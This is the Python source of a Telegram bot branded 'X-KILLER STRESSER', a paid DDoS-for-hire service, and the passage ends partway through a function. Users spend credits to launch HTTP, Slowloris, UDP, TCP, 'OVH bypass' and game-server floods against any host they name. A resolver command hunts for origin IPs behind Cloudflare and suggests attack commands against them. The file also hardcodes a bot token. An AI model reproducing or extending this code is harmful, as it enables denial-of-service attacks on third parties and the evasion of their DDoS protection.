import telebot
import threading
import time
import os
import db
import stresser
import proxies
import resolver

# Start background proxy scraping refresher
proxies.start_refresher()

TOKEN = "8903023125:AAGEG6Y4Xg2bvLnk5iF7Exh8_tAVnyCIaI4"
bot = telebot.TeleBot(TOKEN)

# Initialize database
db.init_db()

# Keep track of active running tests per user (per-user single test enforcement)
running_attacks = {}
active_tests_lock = threading.Lock()

# ══════════════════════════════════════════════════════════════
# LOCALES
# ══════════════════════════════════════════════════════════════
LOCALES = {
    'tr': {
        'welcome': (
            "⚡️ *𝗫-𝗞𝗜𝗟𝗟𝗘𝗥 𝗦𝗧𝗥𝗘𝗦𝗦𝗘𝗥* ⚡️\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🛡️ *Layer 4 & Layer 7 Advanced Stress Tool*\n\n"
            "🤖 *Aktif Bot:* `{proxy_count}`\n"
            "💵 *XC Bakiye:* `{balance:.2f} XC`\n"
            "📦 *Paket:* `{package_name}`\n"
            "⏱️ *Maliyet:* `1 XC / saniye` (Erken durdurma iadelidir!)\n\n"
            "⚙️ *Sistem Komutları:*\n"
            "├─ `/xkiller` - Test başlat\n"
            "├─ `/ts3resolver` - TS3 IP Adresini bul\n"
            "├─ `/profile` - Hesabını görüntüle\n"
            "├─ `/lang` - Dil ayarını değiştir\n"
            "└─ `/stop` - Aktif testini durdur\n\n"
            "⚙️ *Available Methods / Yöntemler:*\n"
            "• `l7`   — L7 Async/HTTP Flood (Güçlü/Strong)\n"
            "• `l7raw`— L7 Raw Socket Flood\n"
            "• `l7slow`— L7 Slowloris (Bağlantı Tüketimi)\n"
            "• `tcp`  — L4 TCP Exhaustion (Büyük Payload)\n"
            "• `udp`  — L4 UDP Flood (Yüksek Bant/High Bandwidth)\n"
            "• `ovh`  — L4 OVH Bypass (Özel Karışım)\n"
            "• `samp` — L4 GTA:SA Multiplayer (Query/Join Flood)\n"
            "• `ts3`  — L4 TeamSpeak 3 (UDP Init/Voice + TCP Query)\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'profile': (
            "👤 *𝗫-𝗞𝗜𝗟𝗟𝗘𝗥 𝗣𝗥𝗢𝗙𝗜𝗟* 👤\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "📊 *Kullanıcı Detayları:*\n"
            "├─ Kullanıcı Adı: @{username}\n"
            "├─ Kullanıcı ID: `{user_id}`\n"
            "└─ Rol: `{role}`\n\n"
            "📦 *Paket & Bakiye:*\n"
            "├─ Paket: `{package_name}`\n"
            "├─ Bakiye: `{balance:.2f} XC`\n"
            "├─ Harcanan: `{spent_xc:.1f} XC`\n"
            "└─ Yapılan Testler: `{total_tests}`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'lang_changed': "Dil başarıyla Türkçe olarak ayarlandı! 🇹🇷",
        'already_running': "❌ *Zaten çalışan bir testiniz var!* Lütfen bitmesini bekleyin veya durdurun.",
        'insufficient_balance': "❌ *Bakiye Yetersiz!*\n• Gereken: `{cost:.1f} XC`\n• Mevcut: `{balance:.2f} XC`",
        'test_initiated': (
            "🚀 *𝗧𝗘𝗦𝗧 𝗕𝗔𝗦𝗟𝗔𝗧𝗜𝗟𝗗𝗜* 🚀\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🎯 *Hedef:* `{target}:{port}`\n"
            "📂 *Mod:* `{mode}`\n"
            "⏱️ *Süre:* `{duration} saniye`\n"
            "💵 *Maliyet:* `{cost:.1f} XC`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'active_counter': (
            "⏳ *𝗧𝗘𝗦𝗧 𝗖𝗔𝗟𝗜𝗦𝗜𝗬𝗢𝗥* ⏳\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "⏱️ *Geçen Süre:* `{elapsed}/{duration} saniye`\n"
            "📊 *İstek/Paket:* `{requests_sent:,}`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'test_completed': (
            "✅ *𝗧𝗘𝗦𝗧 𝗧𝗔𝗠𝗔𝗠𝗟𝗔𝗡𝗗𝗜* ✅\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🎯 *Hedef:* `{target}:{port}`\n"
            "📂 *Mod:* `{mode}`\n"
            "⏱️ *Süre:* `{duration} saniye`\n"
            "📊 *Toplam İstek:* `{requests_sent:,}`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'test_stopped': (
            "🛑 *𝗧𝗘𝗦𝗧 𝗗𝗨𝗥𝗗𝗨𝗥𝗨𝗟𝗗𝗨* 🛑\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🎯 *Hedef:* `{target}:{port}`\n"
            "⏱️ *Çalışma:* `{elapsed}/{duration} saniye`\n"
            "📊 *Toplam İstek:* `{requests_sent:,}`\n"
            "💵 *İade Edilen:* `{refund:.1f} XC`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'test_failed': "❌ *Test Başarısız Oldu!*\nHedef: `{target}`\nHata: {error}",
        'stop_button': "🛑 Durdur / Stop",
        'admin_role': "Yönetici",
        'user_role': "Kullanıcı",
        'admin_stats': (
            "👑 *𝗔𝗗𝗠𝗜𝗡 𝗗𝗔𝗦𝗛𝗕𝗢𝗔𝗥𝗗* 👑\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "👥 *Toplam Kullanıcı:* `{total_users}`\n"
            "⚔️ *Toplam Test:* `{total_tests}`\n"
            "💰 *Toplam Harcanan:* `{total_spent:.2f} XC`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'no_running_test': "❌ Şu anda çalışan aktif bir testiniz bulunmamaktadır.",
        'test_stopping': "⏳ Saldırı durduruluyor, lütfen bekleyin...",
        'invalid_xkiller_usage': (
            "Kullanım: `/xkiller <hedef> <süre> [port] [mod]`\n"
            "Örnek: `/xkiller google.com 60`\n"
            "Modlar: `l7`, `l7raw`, `l7slow`, `tcp`, `udp`, `ovh`, `samp`, `ts3`"
        ),
        'duration_positive': "Süre pozitif bir tam sayı olmalıdır.",
        'duration_max': "Maksimum süre 3600 saniyedir (1 saat).",
        'duration_nan': "Süre bir sayı olmalıdır.",
        'invalid_port_mode': "Geçersiz port veya mod: {value}",
        'invalid_target': "Geçersiz hedef sunucu.",
        'vip_assigned': "✅ *{pkg_name}* paketi başarıyla `{target_uid}` (@{username}) kullanıcısına verildi!\n📅 Günlük limit: `{daily_xc} XC`",
        'vip_removed': "✅ VIP paketi `{target_uid}` (@{username}) kullanıcısından kaldırıldı.",
        'vip_notify_assigned': "🎁 *Tebrikler!* Admin sana *{pkg_name}* paketini verdi!\n📅 Günlük XC limiti: `{daily_xc} XC`",
        'vip_notify_removed': "ℹ️ VIP paketiniz kaldırıldı.",
        'no_package': "Normal (20 XC)",
    },
    'en': {
        'welcome': (
            "⚡️ *𝗫-𝗞𝗜𝗟𝗟𝗘𝗥 𝗦𝗧𝗥𝗘𝗦𝗦𝗘𝗥* ⚡️\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🛡️ *Layer 4 & Layer 7 Advanced Stress Tool*\n\n"
            "🤖 *Active Bots:* `{proxy_count}`\n"
            "💵 *XC Balance:* `{balance:.2f} XC`\n"
            "📦 *Package:* `{package_name}`\n"
            "⏱️ *Cost Rate:* `1 XC / second` (Refund on early stop!)\n\n"
            "⚙️ *System Commands:*\n"
            "├─ `/xkiller` - Launch attack\n"
            "├─ `/ts3resolver` - Resolve TS3 IP\n"
            "├─ `/profile` - View account & usage\n"
            "├─ `/lang` - Change language settings\n"
            "└─ `/stop` - Stop running test\n\n"
            "⚙️ *Available Methods / Yöntemler:*\n"
            "• `l7`   — L7 Async/HTTP Flood (Güçlü/Strong)\n"
            "• `l7raw`— L7 Raw Socket Flood\n"
            "• `l7slow`— L7 Slowloris (Bağlantı Tüketimi)\n"
            "• `tcp`  — L4 TCP Exhaustion (Büyük Payload)\n"
            "• `udp`  — L4 UDP Flood (Yüksek Bant/High Bandwidth)\n"
            "• `ovh`  — L4 OVH Bypass (Özel Karışım)\n"
            "• `samp` — L4 GTA:SA Multiplayer (Query/Join Flood)\n"
            "• `ts3`  — L4 TeamSpeak 3 (UDP Init/Voice + TCP Query)\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'profile': (
            "👤 *𝗫-𝗞𝗜𝗟𝗟𝗘𝗥 𝗣𝗥𝗢𝗙𝗜𝗟𝗘* 👤\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "📊 *Account Details:*\n"
            "├─ Username: @{username}\n"
            "├─ User ID: `{user_id}`\n"
            "└─ Role: `{role}`\n\n"
            "📦 *Package & Balance:*\n"
            "├─ Package: `{package_name}`\n"
            "├─ Balance: `{balance:.2f} XC`\n"
            "├─ Total Spent: `{spent_xc:.1f} XC`\n"
            "└─ Tests Run: `{total_tests}`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'lang_changed': "Language successfully set to English! 🇺🇸",
        'already_running': "❌ *You already have a test running!* Please wait for it to finish or stop it.",
        'insufficient_balance': "❌ *Insufficient Balance!*\n• Needed: `{cost:.1f} XC`\n• Available: `{balance:.2f} XC`",
        'test_initiated': (
            "🚀 *𝗔𝗧𝗧𝗔𝗖𝗞 𝗟𝗔𝗨𝗡𝗖𝗛𝗘𝗗* 🚀\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🎯 *Target:* `{target}:{port}`\n"
            "📂 *Mode:* `{mode}`\n"
            "⏱️ *Duration:* `{duration} seconds`\n"
            "💵 *Cost:* `{cost:.1f} XC`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'active_counter': (
            "⏳ *𝗔𝗧𝗧𝗔𝗖𝗞 𝗥𝗨𝗡𝗡𝗜𝗡𝗚* ⏳\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "⏱️ *Elapsed:* `{elapsed}/{duration} seconds`\n"
            "📊 *Requests/Packets:* `{requests_sent:,}`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'test_completed': (
            "✅ *𝗔𝗧𝗧𝗔𝗖𝗞 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘𝗗* ✅\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🎯 *Target:* `{target}:{port}`\n"
            "📂 *Mode:* `{mode}`\n"
            "⏱️ *Duration:* `{duration} seconds`\n"
            "📊 *Total Req:* `{requests_sent:,}`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'test_stopped': (
            "🛑 *𝗔𝗧𝗧𝗔𝗖𝗞 𝗧𝗘𝗥𝗠𝗜𝗡𝗔𝗧𝗘𝗗* 🛑\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🎯 *Target:* `{target}:{port}`\n"
            "⏱️ *Duration Ran:* `{elapsed}/{duration} seconds`\n"
            "📊 *Total Req:* `{requests_sent:,}`\n"
            "💵 *Refunded:* `{refund:.1f} XC`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'test_failed': "❌ *Test Failed!*\nTarget: `{target}`\nError: {error}",
        'stop_button': "🛑 Stop / Durdur",
        'admin_role': "Admin",
        'user_role': "User",
        'admin_stats': (
            "👑 *𝗔𝗗𝗠𝗜𝗡 𝗗𝗔𝗦𝗛𝗕𝗢𝗔𝗥𝗗* 👑\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "👥 *Total Users:* `{total_users}`\n"
            "⚔️ *Total Tests Run:* `{total_tests}`\n"
            "💰 *Total Spent XC:* `{total_spent:.2f} XC`\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        'no_running_test': "❌ You do not have any active running tests.",
        'test_stopping': "⏳ Stopping test, please wait...",
        'invalid_xkiller_usage': (
            "Usage: `/xkiller <target> <duration> [port] [mode]`\n"
            "Example: `/xkiller google.com 60`\n"
            "Modes: `l7`, `l7raw`, `l7slow`, `tcp`, `udp`, `ovh`, `samp`, `ts3`"
        ),
        'duration_positive': "Duration must be a positive integer.",
        'duration_max': "Maximum duration is 3600 seconds (1 hour).",
        'duration_nan': "Duration must be a number.",
        'invalid_port_mode': "Invalid port or mode: {value}",
        'invalid_target': "Invalid target host.",
        'vip_assigned': "✅ *{pkg_name}* package successfully given to `{target_uid}` (@{username})!\n📅 Daily limit: `{daily_xc} XC`",
        'vip_removed': "✅ VIP package removed from `{target_uid}` (@{username}).",
        'vip_notify_assigned': "🎁 *Congratulations!* Admin gave you the *{pkg_name}* package!\n📅 Daily XC limit: `{daily_xc} XC`",
        'vip_notify_removed': "ℹ️ Your VIP package has been removed.",
        'no_package': "Normal (20 XC)",
    }
}

# ══════════════════════════════════════════════════════════════
# HELPERS
# ══════════════════════════════════════════════════════════════

def get_text(uid, key, **kwargs):
    lang = db.get_user_language(uid)
    if not lang:
        lang = 'tr'
    text = LOCALES.get(lang, LOCALES['tr']).get(key, LOCALES['tr'].get(key, ""))

    fmt_args = kwargs.copy()
    if 'user_id' not in fmt_args:
        fmt_args['user_id'] = uid
    if 'uid' not in fmt_args:
        fmt_args['uid'] = uid

    return text.format(**fmt_args)


def get_package_display(user_id, pkg_key, lang='tr'):
    """Return a display string for the user's package."""
    if not pkg_key or pkg_key not in db.VIP_PACKAGES:
        return LOCALES.get(lang, LOCALES['tr']).get('no_package', 'Normal (20 XC)')
    info = db.VIP_PACKAGES[pkg_key]
    return f"{info['emoji']} {info['name']} ({info['daily_xc']:.0f} XC/gün)"


def clean_target(target):
    target = target.replace('http://', '').replace('https://', '')
    target = target.split('/')[0]
    target = target.split(':')[0]
    return target


def parse_xkiller_args(args, text_original, user_id):
    if len(args) < 3:
        return None, None, None, None, get_text(user_id, 'invalid_xkiller_usage')

    target_raw = args[1]
    duration_raw = args[2]

    target = clean_target(target_raw)
    if not target:
        return None, None, None, None, get_text(user_id, 'invalid_target')

    try:
        duration = int(duration_raw)
        if duration <= 0:
            return None, None, None, None, get_text(user_id, 'duration_positive')
        if duration > 3600:
            return None, None, None, None, get_text(user_id, 'duration_max')
    except ValueError:
        return None, None, None, None, get_text(user_id, 'duration_nan')

    VALID_MODES = ['l7', 'l7raw', 'l7slow', 'tcp', 'udp', 'ovh', 'samp', 'ts3']
    mode = "l7"
    port = None

    if len(args) >= 4:
        arg3 = args[3].lower()
        if arg3 in VALID_MODES:
            mode = arg3
        else:
            try:
                port = int(arg3)
            except ValueError:
                return None, None, None, None, get_text(user_id, 'invalid_port_mode', value=args[3])

    if len(args) >= 5:
        arg4 = args[4].lower()
        if arg4 in VALID_MODES:
            mode = arg4
        else:
            try:
                port = int(arg4)
            except ValueError:
                return None, None, None, None, get_text(user_id, 'invalid_port_mode', value=args[4])

    if port is None:
        if "https://" in target_raw:
            port = 443
        else:
            port = 443 if mode in ("l7", "l7slow", "slow") else 80

    return target, duration, port, mode, None


# ══════════════════════════════════════════════════════════════
# ATTACK WORKER
# ══════════════════════════════════════════════════════════════

def attack_worker(chat_id, user_id, test_id, target, port, duration, mode, stop_event, status_obj, status_msg):
    try:
        stresser_thread = threading.Thread(
            target=stresser.run_stress_test,
            args=(mode, target, port, duration, stop_event, status_obj),
            daemon=True
        )
        stresser_thread.start()

        start_time = time.time()
        last_update_time = start_time

        while stresser_thread.is_alive():
            time.sleep(0.5)
            elapsed = int(time.time() - start_time)
            if elapsed > duration:
                elapsed = duration

            if time.time() - last_update_time >= 3.0:
                last_update_time = time.time()
                try:
                    current_count = status_obj['count']
                    prog_text = get_text(user_id, 'active_counter', elapsed=elapsed, duration=duration, requests_sent=current_count)
                    markup = telebot.types.InlineKeyboardMarkup()
                    markup.add(telebot.types.InlineKeyboardButton(get_text(user_id, 'stop_button'), callback_data=f"stop_{user_id}"))
                    bot.edit_message_text(prog_text, chat_id=chat_id, message_id=status_msg.message_id, parse_mode="Markdown", reply_markup=markup)
                except Exception:
                    pass

        stresser_thread.join()

        end_time = time.time()
        elapsed = int(end_time - start_time)
        if elapsed > duration:
            elapsed = duration
        if elapsed < 1:
            elapsed = 1

        requests_sent = status_obj['count']
        was_stopped = stop_event.is_set()

        if was_stopped:
            refund = float(duration - elapsed)
            if refund > 0:
                db.refund_spent_xc(user_id, refund)
            db.update_test_status(test_id, requests_sent, "stopped")
            stop_report = get_text(user_id, 'test_stopped', target=target, port=port, duration=duration, elapsed=elapsed, requests_sent=requests_sent, refund=refund)
            try:
                bot.edit_message_text(stop_report, chat_id=chat_id, message_id=status_msg.message_id, parse_mode="Markdown")
            except Exception:
                bot.send_message(chat_id, stop_report, parse_mode="Markdown")
        else:
            db.update_test_status(test_id, requests_sent, "completed")
            comp_report = get_text(user_id, 'test_completed', target=target, port=port, mode=mode.upper(), duration=duration, requests_sent=requests_sent)
            try:
                bot.edit_message_text(comp_report, chat_id=chat_id, message_id=status_msg.message_id, parse_mode="Markdown")
            except Exception:
                bot.send_message(chat_id, comp_report, parse_mode="Markdown")

    except Exception as e:
        db.update_test_status(test_id, 0, f"failed: {str(e)}")
        error_msg = get_text(user_id, 'test_failed', target=target, error=str(e))
        bot.send_message(chat_id, error_msg, parse_mode="Markdown")
    finally:
        with active_tests_lock:
            running_attacks.pop(user_id, None)


# ══════════════════════════════════════════════════════════════
# COMMAND HANDLERS
# ══════════════════════════════════════════════════════════════

@bot.message_handler(commands=['start', 'help'])
def send_welcome(message):
    user_id = message.from_user.id
    username = message.from_user.username or "Anonymous"

    db.register_user(user_id, username)
    lang = db.get_user_language(user_id)

    if lang:
        balance, spent_xc, total_tests, reg_time, is_admin, pkg_key, daily_remaining = db.get_balance_info(user_id)
        role = get_text(user_id, 'admin_role' if is_admin else 'user_role')
        pkg_display = get_package_display(user_id, pkg_key, lang)
        welcome_text = get_text(
            user_id, 'welcome',
            balance=balance, role=role,
            proxy_count=proxies.get_proxy_count_str(),
            package_name=pkg_display
        )
        bot.send_message(message.chat.id, welcome_text, parse_mode="Markdown")
    else:
        markup = telebot.types.InlineKeyboardMarkup()
        markup.row(
            telebot.types.InlineKeyboardButton("🇹🇷 Türkçe", callback_data="lang_tr"),
            telebot.types.InlineKeyboardButton("🇺🇸 English", callback_data="lang_en")
        )
        bot.send_message(message.chat.id, "Dil Seçiniz / Choose Language:", reply_markup=markup)


@bot.message_handler(commands=['lang'])
def change_lang(message):
    markup = telebot.types.InlineKeyboardMarkup()
    markup.row(
        telebot.types.InlineKeyboardButton("🇹🇷 Türkçe", callback_data="lang_tr"),
        telebot.types.InlineKeyboardButton("🇺🇸 English", callback_data="lang_en")
    )
    bot.reply_to(message, "Dil Seçiniz / Choose Language:", reply_markup=markup)


@bot.message_handler(commands=['profile', 'balance'])
def check_profile(message):
    user_id = message.from_user.id
    username = message.from_user.username or "Anonymous"

    db.register_user(user_id, username)
    balance, spent_xc, total_tests, reg_time, is_admin, pkg_key, daily_remaining = db.get_balance_info(user_id)

    lang = db.get_user_language(user_id) or 'tr'
    role = get_text(user_id, 'admin_role' if is_admin else 'user_role')
    pkg_display = get_package_display(user_id, pkg_key, lang)

    profile_text = get_text(
        user_id, 'profile',
        username=username, user_id=user_id, role=role,
        balance=balance, spent_xc=spent_xc, total_tests=total_tests,
        package_name=pkg_display
    )
    bot.reply_to(message, profile_text, parse_mode="Markdown")


@bot.message_handler(commands=['xkiller'])
def launch_killer(message):
    user_id = message.from_user.id
    username = message.from_user.username or "Anonymous"

    db.register_user(user_id, username)

    args = message.text.split()
    target, duration, port, mode, error = parse_xkiller_args(args, message.text, user_id)

    if error:
        bot.reply_to(message, f"❌ *Error / Hata:* {error}", parse_mode="Markdown")
        return

    with active_tests_lock:
        if user_id in running_attacks:
            bot.reply_to(message, get_text(user_id, 'already_running'), parse_mode="Markdown")
            return

    balance, spent_xc, total_tests, reg_time, is_admin, pkg_key, daily_remaining = db.get_balance_info(user_id)
    cost = float(duration)

    if balance < cost:
        bot.reply_to(message, get_text(user_id, 'insufficient_balance', cost=cost, balance=balance), parse_mode="Markdown")
        return

    db.add_spent_xc(user_id, cost)
    test_id = db.log_test(user_id, target, port, duration, mode)

    start_text = get_text(user_id, 'test_initiated', target=target, port=port, mode=mode.upper(), duration=duration, cost=cost)

    markup = telebot.types.InlineKeyboardMarkup()
    markup.add(telebot.types.InlineKeyboardButton(get_text(user_id, 'stop_button'), callback_data=f"stop_{user_id}"))

    status_msg = bot.reply_to(message, start_text, parse_mode="Markdown", reply_markup=markup)

    stop_event = threading.Event()
    status_obj = {'count': 0}

    with active_tests_lock:
        running_attacks[user_id] = {
            'event': stop_event,
            'status': status_obj,
            'start_time': time.time(),
            'duration': duration,
            'target': target,
            'port': port,
            'mode': mode,
            'test_id': test_id,
            'message_id': status_msg.message_id
        }

    t = threading.Thread(
        target=attack_worker,
        args=(message.chat.id, user_id, test_id, target, port, duration, mode, stop_event, status_obj, status_msg),
        daemon=True
    )
    t.start()


@bot.message_handler(commands=['stop'])
def stop_attack_cmd(message):
    user_id = message.from_user.id

    with active_tests_lock:
        attack_info = running_attacks.get(user_id)

    if not attack_info:
        bot.reply_to(message, get_text(user_id, 'no_running_test'), parse_mode="Markdown")
        return

    bot.reply_to(message, get_text(user_id, 'test_stopping'), parse_mode="Markdown")
    attack_info['event'].set()


@bot.message_handler(commands=['admin'])
def admin_panel(message):
    user_id = message.from_user.id
    username = message.from_user.username or "Anonymous"

    db.register_user(user_id, username)
    balance, spent_xc, total_tests, reg_time, is_admin, pkg_key, _ = db.get_balance_info(user_id)

    if not is_admin:
        bot.reply_to(message, "❌ *Access Denied! / Erişim Engellendi!*", parse_mode="Markdown")
        return

    total_users, total_tests_all, total_spent_all = db.get_admin_stats()
    admin_msg = get_text(user_id, 'admin_stats', total_users=total_users, total_tests=total_tests_all, total_spent=total_spent_all)
    bot.reply_to(message, admin_msg, parse_mode="Markdown")


@bot.message_handler(commands=['addxc'])
def add_xc(message):
    user_id = message.from_user.id
    username = message.from_user.username or "Anonymous"

    db.register_user(user_id, username)
    balance, spent_xc, total_tests, reg_time, is_admin, pkg_key, _ = db.get_balance_info(user_id)

    if not is_admin:
        bot.reply_to(message, "❌ *Access Denied! / Erişim Engellendi!*", parse_mode="Markdown")
        return

    args = message.text.split()
    if len(args) < 3:
        bot.reply_to(message, "Usage: `/addxc <target_user_id> <amount>`", parse_mode="Markdown")
        return

    try:
        target_uid = int(args[1])
        amount = float(args[2])
    except ValueError:
        bot.reply_to(message, "❌ Invalid user_id or amount.")
        return

    target_user = db.get_user(target_uid)
    if not target_user:
        bot.reply_to(message, "❌ User not found in database.")
        return

    db.add_xc_admin(target_uid, amount)
    bot.reply_to(message, f"✅ Added `{amount} XC` to user `{target_uid}` (@{target_user['username'] or 'N/A'}).", parse_mode="Markdown")

    try:
        bot.send_message(target_uid, f"🎁 *Admin rewarded you with:* `{amount} XC`!", parse_mode="Markdown")
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════
# VIP COMMANDS (Admin only)
# ══════════════════════════════════════════════════════════════

@bot.message_handler(commands=['addvip'])
def add_vip(message):
    """
    Usage: /addvip <user_id> <package>
    Packages: xvip, xmvip, xmplus
    """
    user_id = message.from_user.id
    db.register_user(user_id, message.from_user.username or "Anonymous")
    balance, spent_xc, total_tests, reg_time, is_admin, pkg_key, _ = db.get_balance_info(user_id)

    if not is_admin:
        bot.reply_to(message, "❌ *Access Denied! / Erişim Engellendi!*", parse_mode="Markdown")
        return

    args = message.text.split()
    if len(args) < 3:
        bot.reply_to(
            message,
            "📋 *Kullanım:* `/addvip <user_id> <paket>`\n"
            "Paketler: `xvip` | `xmvip` | `xmplus`\n\n"
            "💎 *X-VIP* — 100 XC/gün\n"
            "👑 *X-MVIP* — 300 XC/gün\n"
            "🔱 *X-M+VIP* — 800 XC/gün",
            parse_mode="Markdown"
        )
        return

    try:
        target_uid = int(args[1])
    except ValueError:
        bot.reply_to(message, "❌ Geçersiz user_id.")
        return

    pkg_input = args[2].lower().strip()
    # Alias normalization
    pkg_map = {
        'xvip': 'xvip', 'x-vip': 'xvip', 'vip': 'xvip',
        'xmvip': 'xmvip', 'x-mvip': 'xmvip', 'mvip': 'xmvip',
        'xmplus': 'xmplus', 'x-m+vip': 'xmplus', 'xm+vip': 'xmplus', 'mplus': 'xmplus',
    }
    pkg_key_new = pkg_map.get(pkg_input)
    if not pkg_key_new:
        bot.reply_to(message, f"❌ Geçersiz paket: `{args[2]}`\nGeçerli paketler: `xvip`, `xmvip`, `xmplus`", parse_mode="Markdown")
        return

    target_user = db.get_user(target_uid)
    if not target_user:
        bot.reply_to(message, "❌ Kullanıcı veritabanında bulunamadı.")
        return

    db.set_vip_package(target_uid, pkg_key_new)
    pkg_info = db.VIP_PACKAGES[pkg_key_new]
    uname = target_user['username'] or 'N/A'

    bot.reply_to(
        message,
        get_text(user_id, 'vip_assigned', pkg_name=pkg_info['name'], target_uid=target_uid, username=uname, daily_xc=pkg_info['daily_xc']),
        parse_mode="Markdown"
    )

    try:
        bot.send_message(
            target_uid,
            get_text(target_uid, 'vip_notify_assigned', pkg_name=pkg_info['name'], daily_xc=pkg_info['daily_xc']),
            parse_mode="Markdown"
        )
    except Exception:
        pass


@bot.message_handler(commands=['removevip'])
def remove_vip(message):
    """Usage: /removevip <user_id>"""
    user_id = message.from_user.id
    db.register_user(user_id, message.from_user.username or "Anonymous")
    balance, spent_xc, total_tests, reg_time, is_admin, pkg_key, _ = db.get_balance_info(user_id)

    if not is_admin:
        bot.reply_to(message, "❌ *Access Denied! / Erişim Engellendi!*", parse_mode="Markdown")
        return

    args = message.text.split()
    if len(args) < 2:
        bot.reply_to(message, "📋 *Kullanım:* `/removevip <user_id>`", parse_mode="Markdown")
        return

    try:
        target_uid = int(args[1])
    except ValueError:
        bot.reply_to(message, "❌ Geçersiz user_id.")
        return

    target_user = db.get_user(target_uid)
    if not target_user:
        bot.reply_to(message, "❌ Kullanıcı veritabanında bulunamadı.")
        return

    db.set_vip_package(target_uid, None)
    uname = target_user['username'] or 'N/A'

    bot.reply_to(
        message,
        get_text(user_id, 'vip_removed', target_uid=target_uid, username=uname),
        parse_mode="Markdown"
    )

    try:
        bot.send_message(target_uid, get_text(target_uid, 'vip_notify_removed'), parse_mode="Markdown")
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════
# ORIGIN IP RESOLVER
# ══════════════════════════════════════════════════════════════

@bot.message_handler(commands=['origin', 'resolve', 'findip'])
def origin_resolve(message):
    """
    /origin <domain> — Cloudflare arkasındaki gerçek IP'yi bulmaya çalışır.
    """
    user_id = message.from_user.id
    args = message.text.split()

    if len(args) < 2:
        bot.reply_to(
            message,
            "🔍 *Origin IP Resolver*\n"
            "──────────────────────────\n"
            "Kullanım: `/origin <domain>`\n"
            "Örnek: `/origin google.com`\n\n"
            "ℹ️ CF arkasındaki gerçek IP'yi DNS, MX, SPF, subdomain \n"
            "taraması ve crt.sh ile bulmaya çalışır.",
            parse_mode="Markdown"
        )
        return

    domain = resolver.clean_domain(args[1])
    if not domain or '.' not in domain:
        bot.reply_to(message, "❌ Geçersiz domain formatı.")
        return

    # Tarama başlıyor mesajı
    scanning_msg = bot.reply_to(
        message,
        f"⏳ *Tarama başlıyor...*\n"
        f"🎯 Domain: `{domain}`\n"
        f"🔎 Yöntemler: DNS • MX • SPF • Subdomain • crt.sh\n"
        f"⏱ Tahmini süre: 15-30 saniye...",
        parse_mode="Markdown"
    )

    def do_resolve():
        try:
            result = resolver.resolve_origin(domain)
            origins = result['origin_candidates']
            cf_ips  = result['cf_ips']
            methods = result['methods_used']

            lines = [
                f"🔍 *ORIGIN IP SONUCU*",
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━",
                f"🎯 *Domain:* `{domain}`",
                f"🔎 *Yöntemler:* `{' • '.join(methods) or 'Yok'}`",
                "",
            ]

            if origins:
                lines.append(f"✅ *ORIGIN IP ADAYLARI ({len(origins)} adet):*")
                for o in origins[:10]:  # Max 10 göster
                    lines.append(
                        f"├─ `{o['ip']}` — `{o['subdomain']}` \n"
                        f"│   *Yöntem:* `{o['method']}`"
                    )
                lines.append("")
                lines.append("💡 *Bu IP’yi direkt hedef al:*")
                for o in origins[:3]:
                    lines.append(f"`/xkiller {o['ip']} 60 80 tcp`")
            else:
                lines.append("❌ *Origin IP bulunamadı.*")
                lines.append("ℹ️ Muhtemelen tüm alt alanlar CF arkasında.")

            if cf_ips:
                lines.append("")
                lines.append(f"☁️ *Cloudflare IP’leri ({len(cf_ips)} adet):*")
                for c in cf_ips[:5]:
                    lines.append(f"├─ `{c['ip']}` — `{c['subdomain']}`")

            lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━")
            final_text = "\n".join(lines)

            try:
                bot.edit_message_text(
                    final_text,
                    chat_id=scanning_msg.chat.id,
                    message_id=scanning_msg.message_id,
                    parse_mode="Markdown"
                )
            except Exception:
                bot.send_message(message.chat.id, final_text, parse_mode="Markdown")

        except Exception as e:
            try:
                bot.edit_message_text(
                    f"❌ Tarama sırasında hata: `{str(e)}`",
                    chat_id=scanning_msg.chat.id,
                    message_id=scanning_msg.message_id,
                    parse_mode="Markdown"
                )
            except Exception:
                pass

    # Arka planda çalıştır (bot bloklanmasın)
    t = threading.Thread(target=do_resolve, daemon=True)
    t.start()

@bot.message_handler(commands=['ts3resolver'])
def ts3_resolve_cmd(message):
    """
    /ts3resolver <domain> — TeamSpeak 3 sunucusunun statik IP/Port bilgisini bulur.
    """
    user_id = message.from_user.id
    args = message.text.split()

    if len(args) < 2:
        bot.reply_to(
            message,
